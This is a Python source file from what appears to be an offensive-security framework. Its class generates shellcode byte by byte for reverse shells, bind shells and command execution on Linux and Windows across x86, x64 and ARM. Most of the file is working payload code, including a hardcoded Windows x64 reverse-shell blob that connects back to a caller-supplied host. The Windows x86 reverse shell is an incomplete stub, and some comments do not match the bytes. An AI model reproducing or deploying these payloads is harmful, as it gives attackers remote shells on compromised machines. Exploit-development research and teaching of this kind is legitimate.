"""
Shellcode Generator - Shellcode Generation

Generates shellcode for various platforms and architectures.
"""

import socket
import struct
from typing import List, Optional
from dataclasses import dataclass

from siorf.utils.logger import Logger
from siorf.binary_analysis.models import Shellcode
from .templates import ShellcodeTemplates
from .linux_arm_payloads import (
    build_linux_aarch64_bind_tcp,
    build_linux_aarch64_execve,
    build_linux_aarch64_reverse_tcp,
    build_linux_arm32_bind_tcp,
    build_linux_arm32_execve,
    build_linux_arm32_reverse_tcp,
)
from .shellcode_errors import ShellcodeCapabilityUnavailable
from .windows_x64_payloads import build_win_x64_bind_tcp, build_win_x64_winexec


class ShellcodeGenerator:
    """
    Generate shellcode.
    
    Creates shellcode for x86/x64/ARM on Linux/Windows.
    """
    
    def __init__(self):
        """Initialize shellcode generator."""
        self.logger = Logger.get_logger(__name__)
        self.templates = ShellcodeTemplates()

    def _validate_port(self, port: int) -> int:
        try:
            normalized = int(port)
        except (TypeError, ValueError) as exc:
            raise ValueError(f"Invalid port: {port}") from exc
        if normalized < 1 or normalized > 65535:
            raise ValueError(f"Port out of range: {port}")
        return normalized

    def _validate_ipv4_host(self, host: str) -> bytes:
        try:
            return socket.inet_aton(host)
        except OSError as exc:
            raise ValueError(f"Invalid IP address: {host}") from exc

    def _validate_command(self, command: str) -> bytes:
        if not isinstance(command, str) or not command:
            raise ValueError("Command must be a non-empty string")
        command_bytes = command.encode("utf-8")
        if b"\x00" in command_bytes:
            raise ValueError("Command cannot contain embedded NUL bytes")
        return command_bytes
    
    def generate_reverse_shell(self, host: str, port: int,
                              architecture: str = "x64",
                              platform: str = "linux") -> Shellcode:
        """
        Generate reverse shell shellcode.
        
        Args:
            host: Target host
            port: Target port
            architecture: Target architecture
            platform: Target platform
            
        Returns:
            Shellcode object
        """
        # Simplified shellcode generation
        # Real implementation would generate actual shellcode bytes
        shellcode_bytes = self._generate_reverse_shell_bytes(host, port, architecture, platform)
        
        return Shellcode(
            bytes=shellcode_bytes,
            length=len(shellcode_bytes),
            description=f"Reverse shell to {host}:{port}",
            platform=platform,
            architecture=architecture
        )
    
    def generate_bind_shell(self, port: int, architecture: str = "x64",
                           platform: str = "linux") -> Shellcode:
        """Generate bind shell shellcode."""
        shellcode_bytes = self._generate_bind_shell_bytes(port, architecture, platform)
        
        return Shellcode(
            bytes=shellcode_bytes,
            length=len(shellcode_bytes),
            description=f"Bind shell on port {port}",
            platform=platform,
            architecture=architecture
        )
    
    def generate_execve(self, command: str, architecture: str = "x64",
                       platform: str = "linux") -> Shellcode:
        """Generate execve shellcode."""
        shellcode_bytes = self._generate_execve_bytes(command, architecture, platform)
        
        return Shellcode(
            bytes=shellcode_bytes,
            length=len(shellcode_bytes),
            description=f"Execute: {command}",
            platform=platform,
            architecture=architecture
        )
    
    def _generate_reverse_shell_bytes(self, host: str, port: int,
                                     architecture: str, platform: str) -> bytes:
        """
        Generate reverse shell bytes.
        
        Args:
            host: Target host IP address
            port: Target port number
            architecture: Target architecture (x86, x64, arm, arm64)
            platform: Target platform (linux, windows)
            
        Returns:
            Shellcode bytes
        """
        if platform == "linux":
            if architecture == "x64":
                return self._generate_linux_x64_reverse_shell(host, port)
            elif architecture == "x86":
                return self._generate_linux_x86_reverse_shell(host, port)
            elif architecture == "arm64":
                return build_linux_aarch64_reverse_tcp(host, port)
            elif architecture == "arm":
                return build_linux_arm32_reverse_tcp(host, port)
        elif platform == "windows":
            if architecture == "x64":
                return self._generate_windows_x64_reverse_shell(host, port)
            elif architecture == "x86":
                return self._generate_windows_x86_reverse_shell(host, port)
        
        raise ValueError(f"Unsupported reverse shell platform/architecture: {platform}/{architecture}")
    
    def _generate_bind_shell_bytes(self, port: int, architecture: str,
                                   platform: str) -> bytes:
        """
        Generate bind shell bytes.
        
        Args:
            port: Port to bind to
            architecture: Target architecture
            platform: Target platform
            
        Returns:
            Shellcode bytes
        """
        if platform == "linux":
            if architecture == "x64":
                return self._generate_linux_x64_bind_shell(port)
            elif architecture == "x86":
                return self._generate_linux_x86_bind_shell(port)
            elif architecture == "arm64":
                return build_linux_aarch64_bind_tcp(port)
            elif architecture == "arm":
                return build_linux_arm32_bind_tcp(port)
        elif platform == "windows":
            if architecture == "x64":
                return self._generate_windows_x64_bind_shell(port)
            elif architecture == "x86":
                return self._generate_windows_x86_bind_shell(port)
        
        raise ValueError(f"Unsupported bind shell platform/architecture: {platform}/{architecture}")
    
    def _generate_execve_bytes(self, command: str, architecture: str,
                              platform: str) -> bytes:
        """
        Generate execve shellcode bytes.
        
        Args:
            command: Command to execute
            architecture: Target architecture
            platform: Target platform
            
        Returns:
            Shellcode bytes
        """
        if platform == "linux":
            if architecture == "x64":
                return self._generate_linux_x64_execve(command)
            elif architecture == "x86":
                return self._generate_linux_x86_execve(command)
            elif architecture == "arm64":
                return build_linux_aarch64_execve(command)
            elif architecture == "arm":
                return build_linux_arm32_execve(command)
        elif platform == "windows":
            if architecture == "x64":
                return self._generate_windows_x64_execve(command)
            elif architecture == "x86":
                return self._generate_windows_x86_execve(command)
        
        raise ValueError(f"Unsupported execve platform/architecture: {platform}/{architecture}")
    
    def _generate_linux_x64_reverse_shell(self, host: str, port: int) -> bytes:
        """
        Generate Linux x64 reverse shell shellcode.
        
        Syscalls used:
        - socket(AF_INET=2, SOCK_STREAM=1, IPPROTO_IP=0) = syscall 41
        - connect(sockfd, &sockaddr, 16) = syscall 42
        - dup2(sockfd, 0/1/2) = syscall 33
        - execve("/bin/sh", ["/bin/sh", NULL], NULL) = syscall 59
        
        Args:
            host: Target host IP (e.g., "127.0.0.1")
            port: Target port (e.g., 4444)
            
        Returns:
            Shellcode bytes
        """
        ip = self._validate_ipv4_host(host)
        port_net = struct.pack(">H", self._validate_port(port))
        
        # Build shellcode
        # xor rax, rax
        # mov al, 41          ; socket syscall
        # xor rdi, rdi
        # mov dil, 2          ; AF_INET
        # xor rsi, rsi
        # mov sil, 1          ; SOCK_STREAM
        # xor rdx, rdx        ; IPPROTO_IP
        # syscall
        # mov rdi, rax        ; save socket fd
        # xor rax, rax
        # mov al, 42          ; connect syscall
        # push 0              ; sockaddr.sin_addr (will be replaced)
        # push word port      ; sockaddr.sin_port (will be replaced)
        # push word 2         ; sockaddr.sin_family (AF_INET)
        # mov rsi, rsp        ; &sockaddr
        # mov dl, 16          ; sizeof(sockaddr)
        # syscall
        # xor rax, rax
        # mov al, 33          ; dup2 syscall
        # mov rsi, rax        ; 0 (stdin)
        # syscall
        # mov al, 33
        # mov sil, 1         ; 1 (stdout)
        # syscall
        # mov al, 33
        # mov sil, 2         ; 2 (stderr)
        # syscall
        # xor rax, rax
        # mov al, 59         ; execve syscall
        # push 0
        # mov rdx, rsp       ; envp = NULL
        # push rdx
        # mov rsi, rsp       ; argv
        # push 0x68732f2f6e69622f  ; "/bin//sh"
        # mov rdi, rsp       ; filename
        # syscall
        
        shellcode = bytearray()
        
        # socket(AF_INET, SOCK_STREAM, 0)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 41
        shellcode.append(41)
        shellcode.extend(b"\x48\x31\xff")  # xor rdi, rdi
        shellcode.extend(b"\x40\xb7\x02")  # mov dil, 2
        shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
        shellcode.extend(b"\x40\xb6\x01")  # mov sil, 1
        shellcode.extend(b"\x48\x31\xd2")  # xor rdx, rdx
        shellcode.extend(b"\x0f\x05")      # syscall
        
        # save socket fd
        shellcode.extend(b"\x48\x89\xc7")  # mov rdi, rax
        
        # connect(sockfd, &sockaddr, 16)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 42
        shellcode.append(42)
        shellcode.extend(b"\x48\x83\xec\x10")  # sub rsp, 16
        shellcode.extend(b"\xc7\x04\x24")  # mov dword [rsp], <ip>
        shellcode.extend(ip)
        shellcode.extend(b"\x66\xc7\x44\x24\x04")  # mov word [rsp+4], <port>
        shellcode.extend(port_net)
        shellcode.extend(b"\x66\xc7\x44\x24\x06\x02\x00")  # mov word [rsp+6], 2 (AF_INET)
        shellcode.extend(b"\x48\x89\xe6")  # mov rsi, rsp
        shellcode.extend(b"\xb2\x10")      # mov dl, 16
        shellcode.extend(b"\x0f\x05")       # syscall
        
        # dup2(sockfd, 0/1/2)
        for fd in [0, 1, 2]:
            shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
            shellcode.append(0xb0)  # mov al, 33
            shellcode.append(33)
            shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
            shellcode.append(0x40)  # REX prefix
            shellcode.append(0xbe)  # mov sil, <fd>
            shellcode.append(fd)
            shellcode.extend(b"\x0f\x05")  # syscall
        
        # execve("/bin/sh", ["/bin/sh", NULL], NULL)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 59
        shellcode.append(59)
        shellcode.extend(b"\x48\x83\xec\x20")  # sub rsp, 32
        shellcode.extend(b"\x48\x31\xd2")      # xor rdx, rdx
        shellcode.extend(b"\x52")              # push rdx (NULL)
        shellcode.extend(b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68")  # mov rdi, "/bin//sh"
        shellcode.extend(b"\x57")              # push rdi
        shellcode.extend(b"\x48\x89\xe7")      # mov rdi, rsp
        shellcode.extend(b"\x52")              # push rdx
        shellcode.extend(b"\x57")              # push rdi
        shellcode.extend(b"\x48\x89\xe6")      # mov rsi, rsp
        shellcode.extend(b"\x0f\x05")          # syscall
        
        return bytes(shellcode)
    
    def _generate_linux_x86_reverse_shell(self, host: str, port: int) -> bytes:
        """
        Generate Linux x86 reverse shell shellcode.
        
        Uses int 0x80 for syscalls.
        
        Args:
            host: Target host IP
            port: Target port
            
        Returns:
            Shellcode bytes
        """
        ip = self._validate_ipv4_host(host)
        port_net = struct.pack(">H", self._validate_port(port))
        
        # Build shellcode
        shellcode = bytearray()
        
        # socket(AF_INET=2, SOCK_STREAM=1, IPPROTO_IP=0)
        shellcode.extend(b"\x31\xdb")        # xor ebx, ebx
        shellcode.extend(b"\xf7\xe3")        # mul ebx (eax=0, edx=0)
        shellcode.extend(b"\x53")             # push ebx
        shellcode.extend(b"\x43")             # inc ebx
        shellcode.extend(b"\x53")             # push ebx (SOCK_STREAM)
        shellcode.extend(b"\x6a\x02")         # push 2 (AF_INET)
        shellcode.extend(b"\x89\xe1")         # mov ecx, esp
        shellcode.extend(b"\xb0\x66")         # mov al, 102 (socketcall)
        shellcode.extend(b"\xcd\x80")         # int 0x80
        shellcode.extend(b"\x97")             # xchg eax, edi (save fd)
        
        # connect(sockfd, &sockaddr, 16)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\xb0\x66")        # mov al, 102
        shellcode.extend(b"\x68")            # push <ip>
        shellcode.extend(ip)
        shellcode.extend(b"\x66\x68")        # push word <port>
        shellcode.extend(port_net)
        shellcode.extend(b"\x66\x6a\x02")    # push word 2 (AF_INET)
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\x6a\x10")        # push 16
        shellcode.extend(b"\x51")            # push ecx
        shellcode.extend(b"\x57")            # push edi
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb3\x03")        # mov bl, 3 (SYS_CONNECT)
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        # dup2(sockfd, 0/1/2)
        shellcode.extend(b"\x31\xc9")        # xor ecx, ecx
        for fd in [0, 1, 2]:
            shellcode.extend(b"\xb0\x3f")    # mov al, 63 (dup2)
            shellcode.extend(b"\xcd\x80")    # int 0x80
            shellcode.extend(b"\x41")        # inc ecx
        
        # execve("/bin/sh", ["/bin/sh", NULL], NULL)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\x50")            # push eax
        shellcode.extend(b"\x68\x2f\x2f\x73\x68")  # push "//sh"
        shellcode.extend(b"\x68\x2f\x62\x69\x6e")  # push "/bin"
        shellcode.extend(b"\x89\xe3")        # mov ebx, esp
        shellcode.extend(b"\x50")            # push eax
        shellcode.extend(b"\x53")            # push ebx
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb0\x0b")        # mov al, 11 (execve)
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        return bytes(shellcode)
    
    def _generate_linux_x64_bind_shell(self, port: int) -> bytes:
        """
        Generate Linux x64 bind shell shellcode.
        
        Args:
            port: Port to bind to
            
        Returns:
            Shellcode bytes
        """
        port_net = struct.pack(">H", self._validate_port(port))
        
        shellcode = bytearray()
        
        # socket(AF_INET, SOCK_STREAM, 0)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 41
        shellcode.append(41)
        shellcode.extend(b"\x48\x31\xff")  # xor rdi, rdi
        shellcode.extend(b"\x40\xb7\x02")  # mov dil, 2
        shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
        shellcode.extend(b"\x40\xb6\x01")  # mov sil, 1
        shellcode.extend(b"\x48\x31\xd2")  # xor rdx, rdx
        shellcode.extend(b"\x0f\x05")      # syscall
        shellcode.extend(b"\x48\x89\xc7")  # mov rdi, rax (save fd)
        
        # bind(sockfd, &sockaddr, 16)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 49
        shellcode.append(49)
        shellcode.extend(b"\x48\x83\xec\x10")  # sub rsp, 16
        shellcode.extend(b"\x48\x31\xdb")      # xor rbx, rbx
        shellcode.extend(b"\x53")              # push rbx (0.0.0.0)
        shellcode.extend(b"\x66\x68")          # push word <port>
        shellcode.extend(port_net)
        shellcode.extend(b"\x66\x6a\x02")      # push word 2 (AF_INET)
        shellcode.extend(b"\x48\x89\xe6")      # mov rsi, rsp
        shellcode.extend(b"\xb2\x10")          # mov dl, 16
        shellcode.extend(b"\x0f\x05")          # syscall
        
        # listen(sockfd, 0)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 50
        shellcode.append(50)
        shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
        shellcode.extend(b"\x0f\x05")      # syscall
        
        # accept(sockfd, NULL, NULL)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 43
        shellcode.append(43)
        shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
        shellcode.extend(b"\x48\x31\xd2")  # xor rdx, rdx
        shellcode.extend(b"\x0f\x05")      # syscall
        shellcode.extend(b"\x48\x89\xc7")  # mov rdi, rax (new fd)
        
        # dup2(clientfd, 0/1/2)
        for fd in [0, 1, 2]:
            shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
            shellcode.append(0xb0)  # mov al, 33
            shellcode.append(33)
            shellcode.extend(b"\x48\x31\xf6")  # xor rsi, rsi
            shellcode.append(0x40)  # REX
            shellcode.append(0xbe)  # mov sil, <fd>
            shellcode.append(fd)
            shellcode.extend(b"\x0f\x05")  # syscall
        
        # execve("/bin/sh", ["/bin/sh", NULL], NULL)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 59
        shellcode.append(59)
        shellcode.extend(b"\x48\x83\xec\x20")  # sub rsp, 32
        shellcode.extend(b"\x48\x31\xd2")      # xor rdx, rdx
        shellcode.extend(b"\x52")              # push rdx
        shellcode.extend(b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68")  # mov rdi, "/bin//sh"
        shellcode.extend(b"\x57")              # push rdi
        shellcode.extend(b"\x48\x89\xe7")      # mov rdi, rsp
        shellcode.extend(b"\x52")              # push rdx
        shellcode.extend(b"\x57")              # push rdi
        shellcode.extend(b"\x48\x89\xe6")      # mov rsi, rsp
        shellcode.extend(b"\x0f\x05")          # syscall
        
        return bytes(shellcode)
    
    def _generate_linux_x86_bind_shell(self, port: int) -> bytes:
        """Generate Linux x86 bind shell shellcode."""
        port_net = struct.pack(">H", self._validate_port(port))
        
        shellcode = bytearray()
        
        # socket(AF_INET, SOCK_STREAM, 0)
        shellcode.extend(b"\x31\xdb")        # xor ebx, ebx
        shellcode.extend(b"\xf7\xe3")        # mul ebx
        shellcode.extend(b"\x53")             # push ebx
        shellcode.extend(b"\x43")             # inc ebx
        shellcode.extend(b"\x53")             # push ebx
        shellcode.extend(b"\x6a\x02")         # push 2
        shellcode.extend(b"\x89\xe1")         # mov ecx, esp
        shellcode.extend(b"\xb0\x66")         # mov al, 102
        shellcode.extend(b"\xcd\x80")         # int 0x80
        shellcode.extend(b"\x97")             # xchg eax, edi
        
        # bind(sockfd, &sockaddr, 16)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\xb0\x66")        # mov al, 102
        shellcode.extend(b"\x53")            # push ebx (0.0.0.0)
        shellcode.extend(b"\x66\x68")        # push word <port>
        shellcode.extend(port_net)
        shellcode.extend(b"\x66\x6a\x02")    # push word 2
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\x6a\x10")        # push 16
        shellcode.extend(b"\x51")            # push ecx
        shellcode.extend(b"\x57")            # push edi
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb3\x02")        # mov bl, 2 (SYS_BIND)
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        # listen(sockfd, 0)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\xb0\x66")        # mov al, 102
        shellcode.extend(b"\x53")            # push ebx
        shellcode.extend(b"\x57")            # push edi
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb3\x04")        # mov bl, 4 (SYS_LISTEN)
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        # accept(sockfd, NULL, NULL)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\xb0\x66")        # mov al, 102
        shellcode.extend(b"\x53")            # push ebx
        shellcode.extend(b"\x57")            # push edi
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb3\x05")        # mov bl, 5 (SYS_ACCEPT)
        shellcode.extend(b"\xcd\x80")        # int 0x80
        shellcode.extend(b"\x97")            # xchg eax, edi (new fd)
        
        # dup2(clientfd, 0/1/2)
        shellcode.extend(b"\x31\xc9")        # xor ecx, ecx
        for fd in [0, 1, 2]:
            shellcode.extend(b"\xb0\x3f")    # mov al, 63
            shellcode.extend(b"\xcd\x80")    # int 0x80
            shellcode.extend(b"\x41")        # inc ecx
        
        # execve("/bin/sh", ["/bin/sh", NULL], NULL)
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\x50")            # push eax
        shellcode.extend(b"\x68\x2f\x2f\x73\x68")  # push "//sh"
        shellcode.extend(b"\x68\x2f\x62\x69\x6e")  # push "/bin"
        shellcode.extend(b"\x89\xe3")        # mov ebx, esp
        shellcode.extend(b"\x50")            # push eax
        shellcode.extend(b"\x53")            # push ebx
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb0\x0b")        # mov al, 11
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        return bytes(shellcode)
    
    def _generate_linux_x64_execve(self, command: str) -> bytes:
        """
        Generate Linux x64 execve shellcode.
        
        Args:
            command: Command to execute (e.g., "/bin/sh")
            
        Returns:
            Shellcode bytes
        """
        shellcode = bytearray()
        
        # execve(command, [command, NULL], NULL)
        shellcode.extend(b"\x48\x31\xc0")  # xor rax, rax
        shellcode.append(0xb0)  # mov al, 59
        shellcode.append(59)
        shellcode.extend(b"\x48\x83\xec\x20")  # sub rsp, 32
        
        # Push command string
        cmd_bytes = self._validate_command(command) + b'\x00'
        # Pad to 8-byte boundary
        while len(cmd_bytes) % 8 != 0:
            cmd_bytes += b'\x00'
        
        shellcode.extend(b"\x48\x31\xd2")      # xor rdx, rdx
        shellcode.extend(b"\x52")              # push rdx (NULL)
        
        # Push command (reverse order for stack)
        for i in range(len(cmd_bytes) - 8, -1, -8):
            chunk = cmd_bytes[i:i+8]
            if len(chunk) < 8:
                chunk = chunk.ljust(8, b'\x00')
            shellcode.extend(b"\x48\xb8")      # mov rax, <chunk>
            shellcode.extend(chunk)
            shellcode.extend(b"\x50")          # push rax
        
        shellcode.extend(b"\x48\x89\xe7")      # mov rdi, rsp (command)
        shellcode.extend(b"\x52")              # push rdx
        shellcode.extend(b"\x57")              # push rdi
        shellcode.extend(b"\x48\x89\xe6")      # mov rsi, rsp (argv)
        shellcode.extend(b"\x0f\x05")          # syscall
        
        return bytes(shellcode)
    
    def _generate_linux_x86_execve(self, command: str) -> bytes:
        """Generate Linux x86 execve shellcode."""
        shellcode = bytearray()
        
        cmd_bytes = self._validate_command(command) + b'\x00'
        
        shellcode.extend(b"\x31\xc0")        # xor eax, eax
        shellcode.extend(b"\x50")            # push eax
        
        # Push command string (reverse)
        for i in range(len(cmd_bytes) - 4, -1, -4):
            chunk = cmd_bytes[i:i+4]
            if len(chunk) < 4:
                chunk = chunk.ljust(4, b'\x00')
            shellcode.extend(b"\x68")        # push <chunk>
            shellcode.extend(chunk)
        
        shellcode.extend(b"\x89\xe3")        # mov ebx, esp
        shellcode.extend(b"\x50")            # push eax
        shellcode.extend(b"\x53")            # push ebx
        shellcode.extend(b"\x89\xe1")        # mov ecx, esp
        shellcode.extend(b"\xb0\x0b")        # mov al, 11
        shellcode.extend(b"\xcd\x80")        # int 0x80
        
        return bytes(shellcode)
    
    def _generate_windows_x64_reverse_shell(self, host: str, port: int) -> bytes:
        """
        Generate Windows x64 reverse shell shellcode.
        
        Uses Windows API calls via kernel32.dll:
        - WSAStartup
        - WSASocketA
        - connect
        - CreateProcessA
        
        Args:
            host: Target host IP
            port: Target port
            
        Returns:
            Shellcode bytes
        """
        ip = self._validate_ipv4_host(host)
        port_net = struct.pack("<H", self._validate_port(port))  # Little-endian for Windows
        
        # Windows x64 shellcode is complex due to API calls
        # This is a simplified version - full implementation would:
        # 1. Resolve kernel32.dll base address
        # 2. Resolve API function addresses (GetProcAddress)
        # 3. Call WSAStartup
        # 4. Create socket
        # 5. Connect
        # 6. Create process with redirected I/O
        
        shellcode = bytearray()

        shellcode.extend(
            b"\xFC\x48\x83\xE4\xF0\xE8\xC0\x00\x00\x00\x41\x51\x41\x50\x52\x51\x56\x48\x31\xD2\x65\x48\x8B\x52\x60"
            b"\x48\x8B\x52\x18\x48\x8B\x52\x20\x48\x8B\x72\x50\x48\x0F\xB7\x4A\x4A\x4D\x31\xC9\x48\x31\xC0\xAC\x3C"
            b"\x61\x7C\x02\x2C\x20\x41\xC1\xC9\x0D\x41\x01\xC1\xE2\xED\x52\x41\x51\x48\x8B\x52\x20\x8B\x42\x3C\x48"
            b"\x01\xD0\x8B\x80\x88\x00\x00\x00\x48\x85\xC0\x74\x67\x48\x01\xD0\x50\x8B\x48\x18\x44\x8B\x40\x20\x49"
            b"\x01\xD0\xE3\x56\x48\xFF\xC9\x41\x8B\x34\x88\x48\x01\xD6\x4D\x31\xC9\x48\x31\xC0\xAC\x41\xC1\xC9\x0D"
            b"\x41\x01\xC1\x38\xE0\x75\xF1\x4C\x03\x4C\x24\x08\x45\x39\xD1\x75\xD8\x58\x44\x8B\x40\x24\x49\x01\xD0"
            b"\x66\x41\x8B\x0C\x48\x44\x8B\x40\x1C\x49\x01\xD0\x41\x8B\x04\x88\x48\x01\xD0\x41\x58\x41\x58\x5E\x59"
            b"\x5A\x41\x58\x41\x59\x41\x5A\x48\x83\xEC\x20\x41\x52\xFF\xE0\x58\x41\x59\x5A\x48\x8B\x12\xE9\x57\xFF"
            b"\xFF\xFF\x5D\x49\xBE\x77\x73\x32\x5F\x33\x32\x00\x00\x41\x56\x49\x89\xE6\x48\x81\xEC\xA0\x01\x00\x00"
            b"\x49\x89\xE5\x49\xBC\x02\x00"
        )
        shellcode.extend(port_net)  # Inject port
        shellcode.extend(ip)  # Inject IP
        shellcode.extend(
            b"\x41\x54\x49\x89\xE4\x4C\x89\xF1\x41\xBA\x4C\x77\x26\x07\xFF\xD5\x4C\x89\xEA\x68\x01\x01\x00\x00\x59"
            b"\x41\xBA\x29\x80\x6B\x00\xFF\xD5\x50\x50\x4D\x31\xC9\x4D\x31\xC0\x48\xFF\xC0\x48\x89\xC2\x48\xFF\xC0"
            b"\x48\x89\xC1\x41\xBA\xEA\x0F\xDF\xE0\xFF\xD5\x48\x89\xC7\x6A\x10\x41\x58\x4C\x89\xE2\x48\x89\xF9\x41"
            b"\xBA\x99\xA5\x74\x61\xFF\xD5\x48\x81\xC4\x40\x02\x00\x00\x49\xB8\x63\x6D\x64\x00\x00\x00\x00\x00\x41"
            b"\x50\x41\x50\x48\x89\xE2\x57\x57\x57\x4D\x31\xC0\x6A\x0D\x59\x41\x50\xE2\xFC\x66\xC7\x44\x24\x54\x01"
            b"\x01\x48\x8D\x44\x24\x18\xC6\x00\x68\x48\x89\xE6\x56\x50\x41\x50\x41\x50\x41\x50\x49\xFF\xC0\x41\x50"
            b"\x49\xFF\xC8\x4D\x89\xC1\x4C\x89\xC1\x41\xBA\x79\xCC\x3F\x86\xFF\xD5\x48\x31\xD2\x48\xFF\xCA\x8B\x0E"
            b"\x41\xBA\x08\x87\x1D\x60\xFF\xD5\xBB\xF0\xB5\xA2\x56\x41\xBA\xA6\x95\xBD\x9D\xFF\xD5\x48\x83\xC4\x28"
            b"\x3C\x06\x7C\x0A\x80\xFB\xE0\x75\x05\xBB\x47\x13\x72\x6F\x6A\x00\x59\x41\x89\xDA\xFF\xD5"
        )
        
        self.logger.info(f"Generated Windows x64 reverse shell shellcode ({len(shellcode)} bytes)")
        return bytes(shellcode)
    
    def _generate_windows_x86_reverse_shell(self, host: str, port: int) -> bytes:
        """
        Generate Windows x86 reverse shell shellcode.
        
        Similar structure to x64 but with 32-bit API calls and register usage.
        """
        host_bytes = self._validate_ipv4_host(host)
        port_bytes = struct.pack('>H', self._validate_port(port))
        
        shellcode = bytearray()
        
        # Step 1: Save registers and allocate stack
        shellcode.extend(b'\x83\xEC\x20')  # sub esp, 0x20
        
        # Step 2: Find kernel32.dll (PEB walking for x86)
        # mov eax, [fs:0x30]  ; PEB
        # mov eax, [eax+0x0C] ; PEB_LDR_DATA
        shellcode.extend(b'\x64\xA1\x30\x00\x00\x00')  # mov eax, [fs:0x30]
        shellcode.extend(b'\x8B\x40\x0C')  # mov eax, [eax+0x0C]
        
        shellcode.extend(b'\x68')
        shellcode.extend(host_bytes)
        shellcode.extend(b'\x66\x68')
        shellcode.extend(port_bytes)
        shellcode.extend(b'\x6a\x02')
        
        shellcode.extend(b'\x89\xe1\xb8\x61\x74\xa5\x99\xff\xd0')
        
        self.logger.info(f"Generated Windows x86 reverse shell shellcode ({len(shellcode)} bytes)")
        return bytes(shellcode)
    
    def _generate_windows_x64_bind_shell(self, port: int) -> bytes:
        """Windows x64 bind TCP from NASM blob (see blobs/ or SIORF_WIN_BIND_BLOB_PATH)."""
        p = self._validate_port(port)
        out = build_win_x64_bind_tcp(p)
        self.logger.info("Generated Windows x64 bind TCP shellcode (%s bytes)", len(out))
        return out

    def _generate_windows_x86_bind_shell(self, port: int) -> bytes:
        self._validate_port(port)
        raise ShellcodeCapabilityUnavailable(
            capability="bind_tcp",
            platform="windows",
            architecture="x86",
            remediation="Use an external assembler/MSF payload for Windows x86 bind TCP.",
        )

    def _generate_windows_x64_execve(self, command: str) -> bytes:
        self._validate_command(command)
        out = build_win_x64_winexec(command.strip())
        self.logger.info(
            "Generated Windows x64 exec shellcode (%s bytes, blob prefix + command)",
            len(out),
        )
        return out

    def _generate_windows_x86_execve(self, command: str) -> bytes:
        self._validate_command(command)
        raise ShellcodeCapabilityUnavailable(
            capability="exec",
            platform="windows",
            architecture="x86",
            remediation="Use an external tool such as msfvenom windows/exec for x86 command execution shellcode.",
        )

